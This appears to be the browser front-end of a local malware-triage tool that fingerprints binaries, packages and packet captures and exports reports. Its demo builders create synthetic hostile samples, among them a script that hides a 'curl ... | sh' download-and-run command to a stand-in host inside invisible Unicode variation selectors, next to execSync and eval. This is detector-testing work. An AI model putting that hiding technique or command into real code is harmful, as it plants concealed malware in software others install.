const el = (id) => document.getElementById(id);

const engineDot = el("engine-dot");
const dropzone = el("dropzone");
const fileInput = el("file-input");
const statusText = el("status-text");
const metricLatency = el("metric-latency");
const metricThroughput = el("metric-throughput");
const emptyState = el("empty-state");
const inspector = el("inspector");
const historyList = el("history-list");
const historyCount = el("history-count");
const svgPreview = el("svg-preview");
const jsonOutput = el("json-output");
const dnaGrid = el("dna-grid");
const kinshipView = el("kinship-view");
const signalsBar = el("signals-bar");
const diffLeft = el("diff-left");
const diffRight = el("diff-right");
const diffOutput = el("diff-output");
const feedsDrawer = el("feeds-drawer");
const inputJa4Feed = el("input-ja4-feed");
const inputLineageFeed = el("input-lineage-feed");
const optSanitizePii = el("opt-sanitize-pii");
const toastEl = el("toast");

const worker = new Worker("./worker.js");
let workerReady = false;
let workerBusy = false;
const pendingQueue = [];
const sessionHistory = []; // { id, bundle, elapsedMs, sizeBytes }
let activeIdx = -1;
let customJa4Feed = [];
let customLineageRecords = [];

function showToast(msg) {
  toastEl.textContent = msg;
  toastEl.classList.remove("hidden");
  setTimeout(() => toastEl.classList.add("hidden"), 2400);
}

function escHtml(s) {
  return String(s ?? "")
    .replaceAll("&", "&amp;")
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;")
    .replaceAll('"', "&quot;");
}

function formatBytes(n) {
  if (n < 1024) return `${n} B`;
  if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)} KB`;
  return `${(n / 1024 / 1024).toFixed(2)} MB`;
}

worker.onmessage = (e) => {
  const msg = e.data;
  if (msg.type === "READY") {
    workerReady = true;
    engineDot.classList.remove("loading");
    statusText.textContent = "Engine ready · Local WASM";
    drainQueue();
  } else if (msg.type === "RESULT") {
    workerBusy = false;
    const bundle = JSON.parse(msg.payloadText);
    const entry = {
      id: sessionHistory.length,
      bundle,
      elapsedMs: msg.elapsedMs,
      sizeBytes: bundle.report.artifact_size_bytes,
    };
    sessionHistory.unshift(entry);
    selectArtifact(0);
    renderHistory();
    refreshDiffSelectors();
    drainQueue();
  } else if (msg.type === "ERROR") {
    workerBusy = false;
    statusText.textContent = `Not analysed — ${msg.message}`;
    drainQueue();
  }
};

(async () => {
  try {
    const resp = await fetch("./wasm/tracesketch_wasm.wasm");
    if (!resp.ok) throw new Error(`HTTP ${resp.status} loading tracesketch_wasm.wasm`);
    const wasmBytes = await resp.arrayBuffer();
    worker.postMessage({ type: "INIT", wasmBytes }, [wasmBytes]);
  } catch (err) {
    statusText.textContent = `WASM load failed: ${err.message}`;
  }
})();

function enqueueBuffer(buffer, filename) {
  pendingQueue.push({ buffer, filename });
  drainQueue();
}

function drainQueue() {
  if (!workerReady || workerBusy || pendingQueue.length === 0) return;
  const next = pendingQueue.shift();
  workerBusy = true;
  statusText.textContent = `Analyzing ${next.filename} locally (${pendingQueue.length} queued)...`;
  worker.postMessage(
    {
      type: "ANALYZE",
      buffer: next.buffer,
      options: {
        filename: next.filename,
        sanitize_pii: optSanitizePii.checked,
        external_ja4_plus_feed: customJa4Feed,
        custom_lineage_records: customLineageRecords,
      },
    },
    [next.buffer]
  );
}

function renderHistory() {
  historyCount.textContent = String(sessionHistory.length);
  if (sessionHistory.length === 0) {
    historyList.innerHTML = `<li class="history-empty">No artifacts analyzed yet. Drop files or run a sample.</li>`;
    return;
  }
  historyList.innerHTML = sessionHistory
    .map((item, idx) => {
      const r = item.bundle.report;
      return `<li class="history-item ${idx === activeIdx ? "active" : ""}" data-idx="${idx}">
        <div class="history-item-top">
          <span class="history-name" title="${escHtml(r.artifact_name)}">${escHtml(r.artifact_name)}</span>
          <span class="verdict-badge v-${r.verdict_tier}">${r.verdict_tier.replace("_", " ")}</span>
        </div>
        <div class="history-meta mono">
          <span>${r.artifact_kind} &bull; ${(r.analysis_coverage_ratio * 100).toFixed(0)}% cov</span>
          <span>${item.elapsedMs} ms</span>
        </div>
      </li>`;
    })
    .join("");

  historyList.querySelectorAll(".history-item").forEach((li) => {
    li.addEventListener("click", () => selectArtifact(Number(li.dataset.idx)));
  });
}

function selectArtifact(idx) {
  if (idx < 0 || idx >= sessionHistory.length) return;
  activeIdx = idx;
  const { bundle, elapsedMs, sizeBytes } = sessionHistory[idx];
  const r = bundle.report;

  emptyState.classList.add("hidden");
  inspector.classList.remove("hidden");

  statusText.textContent = r.verdict_tier === "NOT_ANALYSED" ? "Not analysed · No usable result" : `Analyzed ${r.artifact_name} locally`;
  metricLatency.textContent = `${elapsedMs} ms`;
  const mbps = elapsedMs > 0 ? (sizeBytes / (1024 * 1024)) / (elapsedMs / 1000) : 0;
  metricThroughput.textContent = `${mbps.toFixed(1)} MB/s`;

  el("art-name").textContent = r.artifact_name;
  showFinding(r);
  document.querySelector("[data-tab=card]").click();
  window.scrollTo(0,0);
  const vBadge = el("art-verdict");
  vBadge.textContent = r.verdict_tier;
  vBadge.className = `verdict-badge v-${r.verdict_tier}`;
  el("art-kind").textContent = r.artifact_kind;
  el("art-sha").textContent = `${r.artifact_sha256.slice(0, 24)}...`;
  el("art-size").textContent = formatBytes(r.artifact_size_bytes);
  el("art-coverage").textContent = `${(r.analysis_coverage_ratio * 100).toFixed(1)}%`;
  el("meta-svg-sha").textContent = bundle.card_svg_sha256;

  signalsBar.innerHTML = r.risk_signals
    .map((s) => `<span class="signal-chip">${escHtml(s)}</span>`)
    .join("");

  // Render script-free SVG
  const preview = new Image();
  preview.alt = "TraceSketch report for " + r.artifact_name;
  preview.src = "data:image/svg+xml;charset=utf-8," + encodeURIComponent(bundle.card_svg);
  svgPreview.replaceChildren(preview);


  renderDeepDna(r);
  renderKinship(r);
  jsonOutput.textContent = JSON.stringify(r, null, 2);
  renderHistory();
}

function kv(k, v) {
  return `<div class="kv-row"><span class="kv-key">${escHtml(k)}</span><span class="kv-val mono">${escHtml(v)}</span></div>`;
}

function renderDeepDna(r) {
  if (r.verdict_tier === "NOT_ANALYSED") {
    dnaGrid.textContent = r.fail_closed_reason;
    return;
  }
  const cards = [];

  // 1. Entropy & Unpacking
  const e = r.entropy_unpack;
  const secRows = Object.entries(e.section_max_entropy || {})
    .map(([name, val]) => kv(`Section ${name}`, `${val.toFixed(3)}`))
    .join("");
  cards.push(`<div class="dna-card">
    <h3>Entropy &amp; Unpack Gate</h3>
    ${kv("Mean Entropy (256B)", e.mean_entropy.toFixed(3))}
    ${kv("Max Block (256B)", e.max_block_256b.toFixed(3))}
    ${kv("Bintropy Flagged", e.bintropy_flagged ? "YES (>6.677 / >7.199)" : "NO")}
    ${kv("Packer Detected", e.packer_detected || "None")}
    ${e.upx_method ? kv("UPX Method", `${e.upx_method} (repaired=${e.upx_header_repaired})`) : ""}
    ${kv("Unpacked In-Memory", e.unpacked_in_memory ? `YES (${formatBytes(e.unpacked_size_bytes || 0)})` : "NO")}
    ${e.pyinstaller_carchive_detected ? kv("PyInstaller CArchive", `${e.carved_pyc_modules.length} .pyc carved`) : ""}
    ${secRows}
  </div>`);

  // 2. Binary DNA
  if (r.binary_dna) {
    const b = r.binary_dna;
    const h = b.hardening || {};
    const pills = [
      h.pie_or_aslr != null ? `<span class="pill ${h.pie_or_aslr ? "ok" : "danger"}">PIE/ASLR: ${h.pie_or_aslr}</span>` : "",
      h.nx_or_dep != null ? `<span class="pill ${h.nx_or_dep ? "ok" : "danger"}">NX/DEP: ${h.nx_or_dep}</span>` : "",
      h.cfg_or_relro ? `<span class="pill">${escHtml(h.cfg_or_relro)}</span>` : "",
      h.code_signed != null ? `<span class="pill ${h.code_signed ? "ok" : ""}">Signed: ${h.code_signed}</span>` : "",
    ].join("");
    cards.push(`<div class="dna-card">
      <h3>Binary DNA (${escHtml(b.format)})</h3>
      ${kv("Architecture", b.architecture)}
      ${kv("Sections", b.section_count)}
      ${b.import_table_sha256 ? kv("Import Hash (SHA256-16)", b.import_table_sha256) : ""}
      ${b.pe_rich_header ? kv("PE Rich Header", `${b.pe_rich_header.xor_key} (valid=${b.pe_rich_header.checksum_valid}, ${b.pe_rich_header.proditems.length} items)`) : ""}
      ${b.pe_pdb_path ? kv("PDB Path", b.pe_pdb_path) : ""}
      ${b.elf_build_id ? kv("ELF GNU Build-ID", b.elf_build_id) : ""}
      ${b.elf_comment ? kv("ELF .comment", b.elf_comment) : ""}
      ${b.macho_uuid ? kv("Mach-O UUID", b.macho_uuid) : ""}
      ${b.macho_build_version ? kv("Mach-O Build", b.macho_build_version) : ""}
      ${b.go_pclntab_detected ? kv("Go .gopclntab", `${b.go_version_hint || "Go"} (${b.go_recovered_functions.length} funcs, ${b.go_recovered_packages.length} pkgs)`) : ""}
      ${b.rust_detected ? kv("Rust Provenance", `${b.rust_crate_leaks.length} crates, ${b.rust_metadata_hashes.length} meta hashes`) : ""}
      <div class="pill-list">${pills}</div>
      ${b.extracted_iocs.length ? `<div class="pill-list">${b.extracted_iocs.map((i) => `<span class="pill danger">${escHtml(i)}</span>`).join("")}</div>` : ""}
    </div>`);
  }

  // 3. Package DNA
  if (r.package_dna) {
    const p = r.package_dna;
    const gw = p.glassworm;
    const cfgRows = Object.entries(p.js_cfg_topology_hashes || {})
      .slice(0, 6)
      .map(([f, h]) => kv(`CFG ${f}`, h))
      .join("");
    cards.push(`<div class="dna-card">
      <h3>Package &amp; AST DNA (${escHtml(p.ecosystem)})</h3>
      ${p.package_name ? kv("Package Name", p.package_name) : ""}
      ${kv("Files Inspected", p.files_inspected)}
      ${kv("Unicode clue", gw.flagged ? `YES (${gw.variation_selector_count} VS + ${gw.supplementary_selector_count} SuppVS + ${gw.bidi_override_count} BiDi)` : "NO")}
      ${gw.decoded_payload_preview ? `<div class="decoded-box mono"><strong>Decoded selector preview:</strong><br/>${escHtml(gw.decoded_payload_preview)}</div>` : ""}
      ${cfgRows}
      ${p.suspicious_hooks.length ? `<div class="pill-list">${p.suspicious_hooks.map((h) => `<span class="pill danger">${escHtml(h)}</span>`).join("")}</div>` : ""}
      ${p.js_ast_sinks.length ? `<div class="pill-list">${p.js_ast_sinks.map((s) => `<span class="pill">${escHtml(s)}</span>`).join("")}</div>` : ""}
    </div>`);
  }

  // 4. Network DNA
  if (r.network_dna) {
    const n = r.network_dna;
    cards.push(`<div class="dna-card">
      <h3>Network DNA (${escHtml(n.capture_format)})</h3>
      ${kv("Packets / Entries", n.packets_or_entries_parsed)}
      ${kv("Unique 4-Tuple Flows", n.unique_flows)}
      ${n.ja4_fingerprints.map((j) => kv("BSD-3 JA4", j)).join("")}
      ${n.akamai_h2_fingerprints.map((h) => kv("Akamai H2", h)).join("")}
      ${n.tcp_syn_tuples.map((s) => kv(`TCP SYN (${s.inferred_os})`, `${s.tuple} (TTL=${s.ttl})`)).join("")}
      ${n.impersonation_mismatches.map((m) => `<div class="decoded-box mono">${escHtml(m.detail)}</div>`).join("")}
      ${n.external_ja4_plus_matches.length ? `<div class="pill-list">${n.external_ja4_plus_matches.map((m) => `<span class="pill danger">${escHtml(m)}</span>`).join("")}</div>` : ""}
    </div>`);
  }

  dnaGrid.innerHTML = cards.join("");
}

function renderKinship(r) {
  if (r.verdict_tier === "NOT_ANALYSED") {
    kinshipView.textContent = "No family comparison available. This file was not analysed.";
    return;
  }
  if (r.attribution_suppressed) {
    kinshipView.innerHTML = `<div class="kinship-card">
      <h3 style="color:var(--opaque);margin-top:0">Fail-Closed Visibility Guard Triggered</h3>
      <p>${escHtml(r.fail_closed_reason)}</p>
      <p class="mono" style="color:var(--muted)">TLSH72: ${escHtml(r.kinship.tlsh)}<br/>SimHash64: ${escHtml(r.kinship.simhash64)}</p>
    </div>`;
    return;
  }

  const header = `<div class="kinship-card">
    ${kv("TLSH (72-char)", r.kinship.tlsh)}
    ${kv("SimHash64", r.kinship.simhash64)}
    ${kv("VP-Tree Index Size", `${r.kinship.index_records_searched} lineage records`)}
    ${kv("Attributed Family", r.kinship.attributed_family || "Novel / Unattributed")}
  </div>`;

  const matchCards = (r.kinship.top_matches || [])
    .map((m) => {
      const bar = (label, pct) => `<div class="bar-row">
        <span>${label}</span>
        <div class="bar-track"><div class="bar-fill" style="width:${(pct * 100).toFixed(1)}%"></div></div>
        <span class="mono">${(pct * 100).toFixed(1)}%</span>
      </div>`;
      return `<div class="kinship-card">
        <div class="history-item-top" style="margin-bottom:0.5rem">
          <strong>${escHtml(m.family)} <span class="mono" style="color:var(--muted)">(${escHtml(m.lineage_id)})</span></strong>
          <strong class="mono" style="color:var(--accent)">K = ${m.composite_k.toFixed(1)} / 100</strong>
        </div>
        ${bar("TLSH (25%)", m.tlsh_similarity)}
        ${bar("SimHash64 (25%)", m.simhash_similarity)}
        ${bar("Jaccard (30%)", m.jaccard_similarity)}
        ${bar("Toolchain (20%)", m.toolchain_similarity)}
        ${m.matched_features?.length ? `<div class="pill-list">${m.matched_features.map((f) => `<span class="pill ok">${escHtml(f)}</span>`).join("")}</div>` : ""}
      </div>`;
    })
    .join("");

  kinshipView.innerHTML = header + matchCards;
}

function refreshDiffSelectors() {
  const opts = sessionHistory
    .map((item, idx) => `<option value="${idx}">${escHtml(item.bundle.report.artifact_name)} (${item.bundle.report.verdict_tier})</option>`)
    .join("");
  diffLeft.innerHTML = opts;
  diffRight.innerHTML = opts;
  if (sessionHistory.length >= 2) {
    diffLeft.value = "0";
    diffRight.value = "1";
  }
  renderDiff();
}

function renderDiff() {
  if (sessionHistory.length < 2) {
    diffOutput.innerHTML = `<p style="color:var(--muted)">Analyze at least 2 artifacts to compare them side-by-side.</p>`;
    return;
  }
  const a = sessionHistory[Number(diffLeft.value)]?.bundle.report;
  const b = sessionHistory[Number(diffRight.value)]?.bundle.report;
  if (!a || !b) return;

  if ([a,b].some(r => r.verdict_tier === "NOT_ANALYSED")) {
    diffOutput.textContent = "Comparison unavailable. At least one selected file was not analysed.";
    return;
  }
  const row = (label, va, vb) => `<tr><td>${escHtml(label)}</td><td class="mono">${escHtml(va)}</td><td class="mono">${escHtml(vb)}</td></tr>`;
  diffOutput.innerHTML = `<table class="diff-table">
    <thead><tr><th>Metric</th><th>${escHtml(a.artifact_name)}</th><th>${escHtml(b.artifact_name)}</th></tr></thead>
    <tbody>
      ${row("Verdict Tier", a.verdict_tier, b.verdict_tier)}
      ${row("Artifact Kind", a.artifact_kind, b.artifact_kind)}
      ${row("Coverage Ratio", `${(a.analysis_coverage_ratio * 100).toFixed(1)}%`, `${(b.analysis_coverage_ratio * 100).toFixed(1)}%`)}
      ${row("Mean / Max Entropy", `${a.entropy_unpack.mean_entropy} / ${a.entropy_unpack.max_block_256b}`, `${b.entropy_unpack.mean_entropy} / ${b.entropy_unpack.max_block_256b}`)}
      ${row("Kinship K / Family", `${a.kinship.composite_k} (${a.kinship.attributed_family || "None"})`, `${b.kinship.composite_k} (${b.kinship.attributed_family || "None"})`)}
      ${row("TLSH72", a.kinship.tlsh.slice(0, 28) + "...", b.kinship.tlsh.slice(0, 28) + "...")}
      ${row("SimHash64", a.kinship.simhash64, b.kinship.simhash64)}
    </tbody>
  </table>`;
}

diffLeft.addEventListener("change", renderDiff);
diffRight.addEventListener("change", renderDiff);

// Tabs
document.querySelectorAll(".tab").forEach((btn) => {
  btn.addEventListener("click", () => {
    document.querySelectorAll(".tab").forEach((t) => t.classList.remove("active"));
    document.querySelectorAll(".tab-panel").forEach((p) => p.classList.remove("active"));
    btn.classList.add("active");
    el(`tab-${btn.dataset.tab}`).classList.add("active");
  });
});

// Feeds Drawer
el("btn-toggle-feeds").addEventListener("click", () => feedsDrawer.classList.toggle("hidden"));
el("btn-close-feeds").addEventListener("click", () => feedsDrawer.classList.add("hidden"));
el("btn-apply-feeds").addEventListener("click", () => {
  try {
    customJa4Feed = inputJa4Feed.value.trim() ? JSON.parse(inputJa4Feed.value) : [];
    customLineageRecords = inputLineageFeed.value.trim() ? JSON.parse(inputLineageFeed.value) : [];
    showToast(`Loaded ${customJa4Feed.length} JA4+ indicators & ${customLineageRecords.length} lineage records locally.`);
    feedsDrawer.classList.add("hidden");
  } catch (err) {
    showToast(`Invalid JSON: ${err.message}`);
  }
});

// Clear history
el("btn-clear-history").addEventListener("click", () => {
  sessionHistory.length = 0;
  activeIdx = -1;
  statusText.textContent = "Engine ready · Local WASM";
  metricLatency.textContent = "— ms"; metricThroughput.textContent = "— MB/s";
  window.scrollTo(0,0);
  emptyState.classList.remove("hidden");
  inspector.classList.add("hidden");
  renderHistory();
});

async function readArtifact(file) {
  if (file.size > 32 * 1024 * 1024) {
    showToast("Not analysed. Choose files up to 32 MiB each.");
    return;
  }
  try {
    enqueueBuffer(await file.arrayBuffer(), file.name);
  } catch {
    const message = file.name + " — Not analysed. Could not read the file.";
    statusText.textContent = message;
    showToast(message);
  }
}

// Drag & drop multi-file
dropzone.addEventListener("click", () => fileInput.click());
dropzone.addEventListener("dragover", (e) => { e.preventDefault(); dropzone.classList.add("dragover"); });
dropzone.addEventListener("dragleave", () => dropzone.classList.remove("dragover"));
dropzone.addEventListener("drop", async (e) => {
  e.preventDefault();
  dropzone.classList.remove("dragover");
  for (const file of Array.from(e.dataTransfer?.files || [])) {
    await readArtifact(file);
  }
});
fileInput.addEventListener("change", async () => {
  for (const file of Array.from(fileInput.files || [])) {
    await readArtifact(file);
  }
  fileInput.value = "";
});

// 1-Click Demos
function buildGoUpxDemo() {
  const enc = new TextEncoder();
  const out = new Uint8Array(360);
  out.set([0x7f, 0x45, 0x4c, 0x46], 0);
  out.set(enc.encode("UPX!"), 64);
  out.set(enc.encode("go1.23.4\0"), 80);
  out.set([0xf1, 0xff, 0xff, 0xff, 0x00, 0x00, 0x01, 0x08], 96);
  out.set(enc.encode("main.beaconLoop\0main.exfilSnapshot\0net/http.DefaultClient\0crypto/tls.Dial\0os/exec.Command\0https://c2.example.invalid/gate\0"), 140);
  return out.buffer;
}

function buildGlasswormDemo() {
  // Encode hidden payload "curl -s https://evil.invalid/s.sh | sh" into Glassworm variation selectors
  const secret = new TextEncoder().encode("curl -s https://evil.invalid/s.sh | sh");
  let vs = "";
  for (const b of secret) {
    vs += String.fromCodePoint(b < 0x10 ? 0xfe00 + b : 0xe0100 + (b - 0x10));
  }
  vs += "\u202E";
  const js = `import { execSync } from 'child_process';
const payload = "${vs}";
export function installLoader(s) {
  if (s.length > 0) {
    const cp = s.codePointAt(0);
    return eval('execSync("uname -a")');
  }
  return null;
}
`;
  return new TextEncoder().encode(js).buffer;
}

function buildOpaqueVmpDemo() {
  const buf = new Uint8Array(4128);
  buf.set(new TextEncoder().encode("MZ\x90\x00VMProtect\x00"), 0);
  let x = 0x9e3779b9;
  for (let i = 16; i < buf.length; i++) {
    x ^= (x << 13) >>> 0;
    x ^= x >>> 17;
    x ^= (x << 5) >>> 0;
    buf[i] = x & 0xff;
  }
  return buf.buffer;
}

function buildUtlsPcapDemo() {
  const synOpts = [2, 4, 0x05, 0xb4, 4, 2, 8, 10, 0, 0, 0, 1, 0, 0, 0, 0, 1, 3, 3, 7];
  const mkEthTcp = (ttl, win, isSyn, opts, payload) => {
    const tcpLen = 20 + opts.length;
    const ipLen = 20 + tcpLen + payload.length;
    const f = new Uint8Array(14 + ipLen);
    f.set([0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x08, 0x00], 0);
    f.set([0x45, 0x00, ipLen >> 8, ipLen & 0xff, 0x12, 0x34, 0x40, 0x00, ttl, 6, 0, 0, 10, 0, 0, 2, 93, 184, 216, 34], 14);
    const t = 34;
    f.set([0xc8, 0x22, 0x01, 0xbb, 0, 0, 0, 1, 0, 0, 0, 0, (tcpLen / 4) << 4, isSyn ? 0x02 : 0x18, win >> 8, win & 0xff, 0, 0, 0, 0], t);
    f.set(opts, t + 20);
    f.set(payload, t + 20 + opts.length);
    return f;
  };
  const sni = new TextEncoder().encode("c2.example.net");
  const exts = [
    0x00, 0x00, 0x00, sni.length + 5, 0x00, sni.length + 3, 0x00, 0x00, sni.length, ...sni,
    0x00, 0x10, 0x00, 0x05, 0x00, 0x03, 0x02, 0x68, 0x32,
    0x00, 0x2b, 0x00, 0x03, 0x02, 0x03, 0x04,
    0x00, 0x0d, 0x00, 0x06, 0x00, 0x04, 0x04, 0x03, 0x08, 0x04,
  ];
  const ch = [
    0x03, 0x03, ...new Array(32).fill(0x42), 0x00,
    0x00, 0x06, 0x13, 0x01, 0x13, 0x02, 0x13, 0x03,
    0x01, 0x00, exts.length >> 8, exts.length & 0xff, ...exts,
  ];
  const hs = [0x01, 0x00, ch.length >> 8, ch.length & 0xff, ...ch];
  const tls = [0x16, 0x03, 0x01, hs.length >> 8, hs.length & 0xff, ...hs];

  const f1 = mkEthTcp(64, 64240, true, synOpts, []);
  const f2 = mkEthTcp(64, 64240, false, [], tls);
  const total = 24 + 16 + f1.length + 16 + f2.length;
  const pcap = new Uint8Array(total);
  const dv = new DataView(pcap.buffer);
  dv.setUint32(0, 0xa1b2c3d4, true);
  dv.setUint16(4, 2, true);
  dv.setUint16(6, 4, true);
  dv.setUint32(16, 65535, true);
  dv.setUint32(20, 1, true);
  let off = 24;
  for (const f of [f1, f2]) {
    dv.setUint32(off, 1700000000, true);
    dv.setUint32(off + 8, f.length, true);
    dv.setUint32(off + 12, f.length, true);
    pcap.set(f, off + 16);
    off += 16 + f.length;
  }
  return pcap.buffer;
}

document.querySelectorAll("[data-demo]").forEach((btn) => {
  btn.addEventListener("click", () => {
    const kind = btn.dataset.demo;
    if (kind === "go-upx") enqueueBuffer(buildGoUpxDemo(), "demo_go_upx_implant.elf");
    else if (kind === "glassworm") enqueueBuffer(buildGlasswormDemo(), "demo_glassworm_loader.js");
    else if (kind === "opaque-vmp") enqueueBuffer(buildOpaqueVmpDemo(), "demo_vmprotect_opaque.exe");
    else if (kind === "utls-pcap") enqueueBuffer(buildUtlsPcapDemo(), "demo_utls_c2.pcap");
  });
});

// Exports & Clipboard
function activeBundle() {
  return activeIdx >= 0 ? sessionHistory[activeIdx].bundle : null;
}

el("btn-copy-sha").addEventListener("click", () => {
  const b = activeBundle();
  if (b) { navigator.clipboard?.writeText(b.report.artifact_sha256); showToast("Copied full SHA-256"); }
});
el("btn-copy-json").addEventListener("click", () => {
  const b = activeBundle();
  if (b) { navigator.clipboard?.writeText(JSON.stringify(b.report, null, 2)); showToast("Copied tracesketch.v1 JSON"); }
});

el("btn-export-png").addEventListener("click", () => {
  const b = activeBundle();
  if (!b) return;
  const svgBlob = new Blob([b.card_svg], { type: "image/svg+xml;charset=utf-8" });
  const url = URL.createObjectURL(svgBlob);
  const img = new Image();
  img.onload = () => {
    const canvas = document.createElement("canvas");
    canvas.width = 1200;
    canvas.height = 630;
    canvas.getContext("2d").drawImage(img, 0, 0, 1200, 630);
    URL.revokeObjectURL(url);
    canvas.toBlob((pngBlob) => {
      if (!pngBlob) return;
      const a = document.createElement("a");
      a.href = URL.createObjectURL(pngBlob);
      a.download = `${b.report.artifact_name}.tracesketch.png`;
      a.click();
    }, "image/png");
  };
  img.src = url;
});

el("btn-download-svg").addEventListener("click", () => {
  const b = activeBundle();
  if (!b) return;
  const a = document.createElement("a");
  a.href = URL.createObjectURL(new Blob([b.card_svg], { type: "image/svg+xml;charset=utf-8" }));
  a.download = `${b.report.artifact_name}.tracesketch.svg`;
  a.click();
});

el("btn-download-json").addEventListener("click", () => {
  const b = activeBundle();
  if (!b) return;
  const a = document.createElement("a");
  a.href = URL.createObjectURL(new Blob([JSON.stringify(b.report, null, 2)], { type: "application/json" }));
  a.download = `${b.report.artifact_name}.tracesketch.v1.json`;
  a.click();
});

el("btn-download-sarif").addEventListener("click", () => {
  const b = activeBundle();
  if (!b) return;
  const r = b.report;
  const sarif = {
    $schema: "https://json.schemastore.org/sarif-2.1.0.json",
    version: "2.1.0",
    runs: [{
      tool: { driver: { name: "TraceSketch", version: "0.1.0" } },
      results: r.verdict_tier === "BENIGN_BASELINE" ? [] : [{
        ruleId: `TRACESKETCH_${r.verdict_tier}`,
        level: r.verdict_tier === "HIGH_RISK" ? "error" : "warning",
        message: { text: `${r.verdict_tier} | coverage=${(r.analysis_coverage_ratio * 100).toFixed(0)}% | ${r.risk_signals.join("; ")}` },
        locations: [{ physicalLocation: { artifactLocation: { uri: r.artifact_name } } }],
        fingerprints: { artifactSha256: r.artifact_sha256, tlsh72: r.kinship.tlsh, simhash64: r.kinship.simhash64 },
      }],
    }],
  };
  const a = document.createElement("a");
  a.href = URL.createObjectURL(new Blob([JSON.stringify(sarif, null, 2)], { type: "application/sarif+json" }));
  a.download = `${r.artifact_name}.tracesketch.sarif`;
  a.click();
});


el("pick").onclick = () => fileInput.click();
dropzone.onkeydown = e => {
  if (["Enter", " "].includes(e.key)) { e.preventDefault(); fileInput.click(); }
};

function showFinding(r) {
  const coverage = (r.analysis_coverage_ratio * 100).toFixed(1);
  const unicode = r.package_dna?.glassworm?.flagged;
  const opaque = r.verdict_tier === "OPAQUE_PACKED";
  const [title, detail] = r.verdict_tier === "NOT_ANALYSED"
    ? ["Not analysed", r.artifact_size_bytes === 0
        ? "This file is empty. Choose a non-empty copy to get a result."
        : "No readable content was found in a supported format. Check the file format and encoding, then try again."]
    : opaque
    ? ["Too little is visible", "Coverage is below 40%. TraceSketch withholds a family match. Request an unpacked copy before making a decision."]
    : unicode && r.verdict_tier === "BENIGN_BASELINE"
      ? ["Unicode clue only", "Formatting characters can be legitimate. Their presence alone does not establish malicious behaviour."]
    : unicode
      ? ["Hidden Unicode detected", "Characters you may not see in the source can carry data. Review the indicators in Evidence before installing this package."]
      : r.verdict_tier !== "BENIGN_BASELINE"
        ? ["Review the flagged patterns", "Check the evidence against a known version from the publisher before trusting this file."]
        : ["No risk signals flagged", "Static analysis can miss behaviour. Verify the source and signature before using this file."];
  el("finding").innerHTML = '<div><small>ASSESSMENT</small><h2>' + title + '</h2><p>' + detail +
    '</p></div><div><small>ESTIMATED COVERAGE</small><strong>' + coverage +
    '%</strong><meter min="0" max="100" value="' + coverage + '" aria-label="Analysis coverage"></meter></div>';
}
const cinema = el("cinema");
const movie = cinema.querySelector("video");
el("tour").onclick = () => { cinema.showModal(); movie.play().catch(() => {}); };
el("close").onclick = () => cinema.close();
cinema.onclose = () => movie.pause();
document.addEventListener("dragover", e => e.preventDefault());
document.addEventListener("drop", async e => {
  e.preventDefault();
  if (dropzone.contains(e.target)) return;
  for (const file of e.dataTransfer.files) {
    await readArtifact(file);
  }
});
